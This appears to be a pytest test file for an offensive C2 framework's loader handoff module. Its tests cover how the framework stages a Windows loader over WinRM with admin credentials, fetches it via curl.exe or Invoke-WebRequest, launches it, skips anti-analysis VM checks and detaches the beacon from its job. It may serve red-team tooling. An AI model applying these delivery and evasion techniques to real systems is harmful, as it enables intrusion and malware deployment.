"""CompressLoader handoff fixes: stage host, AA env, rebuild, fetch retry."""

from __future__ import annotations

import os
import time
from pathlib import Path

import pytest

from modules import lazy_handoff

REPO_ROOT = Path(__file__).resolve().parent.parent


def test_tracked_stub_uses_gs_free_peb_resolver():
    """The shipped Windows stub must resolve the PEB without gs:0x60."""
    text = (REPO_ROOT / "sessions/implant/stub.c").read_text(encoding="utf-8", errors="replace")
    assert "gs:0x60" not in text
    assert "rdgsbase" in text.lower()


def test_stage_host_prefers_bind_address():
    payload = {"c2_bind_address": "192.168.122.1", "lhost": "172.17.0.1"}
    assert lazy_handoff._stage_host(payload, "192.168.56.10") == "192.168.122.1"


def test_stage_host_falls_back_to_lhost_when_bind_wildcard(monkeypatch):
    monkeypatch.setattr(lazy_handoff, "_reachable_source_ip", lambda target: "")
    payload = {"c2_bind_address": "0.0.0.0", "lhost": "10.0.0.5"}
    assert lazy_handoff._stage_host(payload, "10.0.0.9") == "10.0.0.5"


def test_anti_analysis_prefix_lab_skips_every_vm_check():
    prefix = lazy_handoff._anti_analysis_ps_prefix({"anti_analysis": {"allow_vm_build": True}})
    for name in ("AA_SKIP_DEBUGGER", "AA_SKIP_BIOS", "AA_SKIP_UPTIME", "AA_SKIP_RAM"):
        assert f"$env:{name}='1';" in prefix


def test_anti_analysis_prefix_engagement_honours_flags():
    prefix = lazy_handoff._anti_analysis_ps_prefix({"anti_analysis": {"allow_vm_build": False, "skip_uptime": 1}})
    assert "$env:AA_SKIP_UPTIME='1';" in prefix
    assert "$env:AA_SKIP_BIOS='0';" in prefix


def test_compressloader_stale_ignores_engagement_builds(tmp_path):
    payload = {"anti_analysis": {"allow_vm_build": False}}
    assert lazy_handoff._compressloader_stale(payload, tmp_path) is False


def test_compressloader_stale_flags_missing_loader_marker(tmp_path, monkeypatch):
    root = tmp_path / "external/.exploit/CompressLoader"
    root.mkdir(parents=True)
    (root / "loader4.c").write_text("source")
    (root / "loader4.exe").write_bytes(b"old loader without markers")
    monkeypatch.setattr(lazy_handoff, "__file__", str(tmp_path / "modules" / "lazy_handoff.py"))
    assert lazy_handoff._compressloader_stale({"anti_analysis": {"allow_vm_build": True}}, tmp_path) is True


def test_parse_loader_size():
    assert lazy_handoff._parse_loader_size("noise\nLOADER:2048\n") == 2048
    assert lazy_handoff._parse_loader_size("LOADER:0") == 0
    assert lazy_handoff._parse_loader_size("noise") == 0


def _winrm_payload() -> dict:
    return {
        "start_user": "Administrator",
        "start_pass": "DomainAdminPassword.",
        "c2_bind_address": "192.168.122.1",
        "http_port": 8080,
        "c2_port": 4444,
    }


def test_winrm_fetch_retry_after_listener_start(tmp_path, monkeypatch):
    calls = []
    ensured = []

    def fake_exec(target, user, password, command, timeout):
        calls.append(command)
        if "tasklist" in command:
            return True, "Image Name\nloader4.exe"
        if "curl.exe" in command:
            return (True, "LOADER:2048") if len([c for c in calls if "curl.exe" in c]) > 1 else (False, "LOADER:0")
        return True, ""

    monkeypatch.setattr(lazy_handoff, "_winrm_exec", fake_exec)
    monkeypatch.setattr(lazy_handoff, "_winrm_exec_ps", fake_exec)
    monkeypatch.setattr(lazy_handoff, "_ensure_stage_listener", lambda payload, tlog: ensured.append(True) or True)
    monkeypatch.setattr(lazy_handoff, "_automated_beacon_needs_build", lambda *a, **k: False)
    monkeypatch.setattr(lazy_handoff, "_compressloader_stale", lambda *a, **k: False)
    monkeypatch.setattr(lazy_handoff, "_run_chain_prep", lambda *a, **k: True)
    monkeypatch.setattr(lazy_handoff, "_remote_loader_hash", lambda *a, **k: "")
    (tmp_path / "loader4.exe").write_bytes(b"L" * 2048)
    (tmp_path / "payload.bin").write_bytes(b"P" * 16)
    ok = lazy_handoff._deploy_windows_loader_winrm(_winrm_payload(), lambda text: None, tmp_path, "192.168.56.10")
    assert ok is True
    assert ensured == [True]
    assert any("curl.exe" in c for c in calls)
    assert any("Start-Process" in c for c in calls)


def test_winrm_fetch_powershell_fallback(tmp_path, monkeypatch):
    calls = []

    def fake_exec(target, user, password, command, timeout):
        calls.append(command)
        if "tasklist" in command:
            return True, "Image Name\nloader4.exe"
        if "curl.exe" in command:
            return False, "LOADER:0"
        if "Invoke-WebRequest" in command:
            return True, "LOADER:2048"
        return True, ""

    monkeypatch.setattr(lazy_handoff, "_winrm_exec", fake_exec)
    monkeypatch.setattr(lazy_handoff, "_winrm_exec_ps", fake_exec)
    monkeypatch.setattr(lazy_handoff, "_ensure_stage_listener", lambda payload, tlog: True)
    monkeypatch.setattr(lazy_handoff, "_automated_beacon_needs_build", lambda *a, **k: False)
    monkeypatch.setattr(lazy_handoff, "_compressloader_stale", lambda *a, **k: False)
    monkeypatch.setattr(lazy_handoff, "_run_chain_prep", lambda *a, **k: True)
    monkeypatch.setattr(lazy_handoff, "_remote_loader_hash", lambda *a, **k: "")
    (tmp_path / "loader4.exe").write_bytes(b"L" * 2048)
    (tmp_path / "payload.bin").write_bytes(b"P" * 16)
    ok = lazy_handoff._deploy_windows_loader_winrm(_winrm_payload(), lambda text: None, tmp_path, "192.168.56.10")
    assert ok is True
    assert any("Invoke-WebRequest" in c for c in calls)


def test_stage2_dropper_breaks_away_from_winrm_job():
    """The stage-2 dropper must detach the beacon from the WinRM job."""
    text = (REPO_ROOT / "sessions/implant/stub.c").read_text(encoding="utf-8", errors="replace")
    assert "CREATE_BREAKAWAY_FROM_JOB" in text
    assert "DETACHED_PROCESS" in text


def test_compressloader_stale_flags_loader_without_job_escape(tmp_path, monkeypatch):
    """A loader built before the job-escape fix must be treated as stale."""
    root = tmp_path / "CompressLoader"
    root.mkdir()
    (root / "loader4.c").write_text("source")
    (root / "loader4.exe").write_bytes(b"LZ_PEB_RDGSBASE LZ_ALLOW_VM")
    monkeypatch.setattr(lazy_handoff, "_compressloader_root", lambda: root)
    payload = {"anti_analysis": {"allow_vm_build": True}}
    assert lazy_handoff._compressloader_stale(payload, tmp_path) is True
    (root / "loader4.exe").write_bytes(b"LZ_PEB_RDGSBASE LZ_ALLOW_VM LZ_LOADER_BREAKAWAY")
    assert lazy_handoff._compressloader_stale(payload, tmp_path) is False


def test_chain_artifacts_fresh_rejects_preexisting_artifacts(tmp_path):
    """A forced prep must not accept artefacts older than the prep start."""
    loader = tmp_path / "loader4.exe"
    stage = tmp_path / "payload.bin"
    loader.write_bytes(b"L" * 2048)
    stage.write_bytes(b"P" * 64)
    old = time.time() - 3600
    os.utime(loader, (old, old))
    os.utime(stage, (old, old))
    started_at = time.time()
    assert lazy_handoff._chain_artifacts_fresh(loader, stage, started_at) is False
    os.utime(loader, (started_at, started_at))
    os.utime(stage, (started_at, started_at))
    assert lazy_handoff._chain_artifacts_fresh(loader, stage, started_at) is True


def test_compressloader_checkin_wait_exceeds_raw_timeout():
    """The loader->stub->beacon chain needs more than the legacy 90s budget."""
    assert lazy_handoff._COMPRESSLOADER_CHECKIN_WAIT_S > 90.0


def test_operator_c2_tls_context_allows_legacy_cipher():
    """The operator client must negotiate the C2's legacy ECDHE-RSA-AES256-SHA.

    OpenSSL 3's default SECLEVEL=2 rejects it, so the check-in probe and
    result queries failed with SSLV3_ALERT_HANDSHAKE_FAILURE and a live
    beacon was never recognised.
    """
    from modules.bof_delivery import _c2_ssl_context

    context = _c2_ssl_context()
    names = {cipher["name"] for cipher in context.get_ciphers()}
    assert "ECDHE-RSA-AES256-SHA" in names


def test_operator_c2_tls_context_pins_listener_certificate():
    """Legacy suites are allowed, but only for the C2's own certificate."""
    import ssl
    from pathlib import Path

    from modules.bof_delivery import BASE_DIR, _c2_ssl_context

    if not (Path(BASE_DIR) / "cert.pem").is_file():
        pytest.skip("no listener certificate in this checkout")
    context = _c2_ssl_context()
    assert context.verify_mode == ssl.CERT_REQUIRED
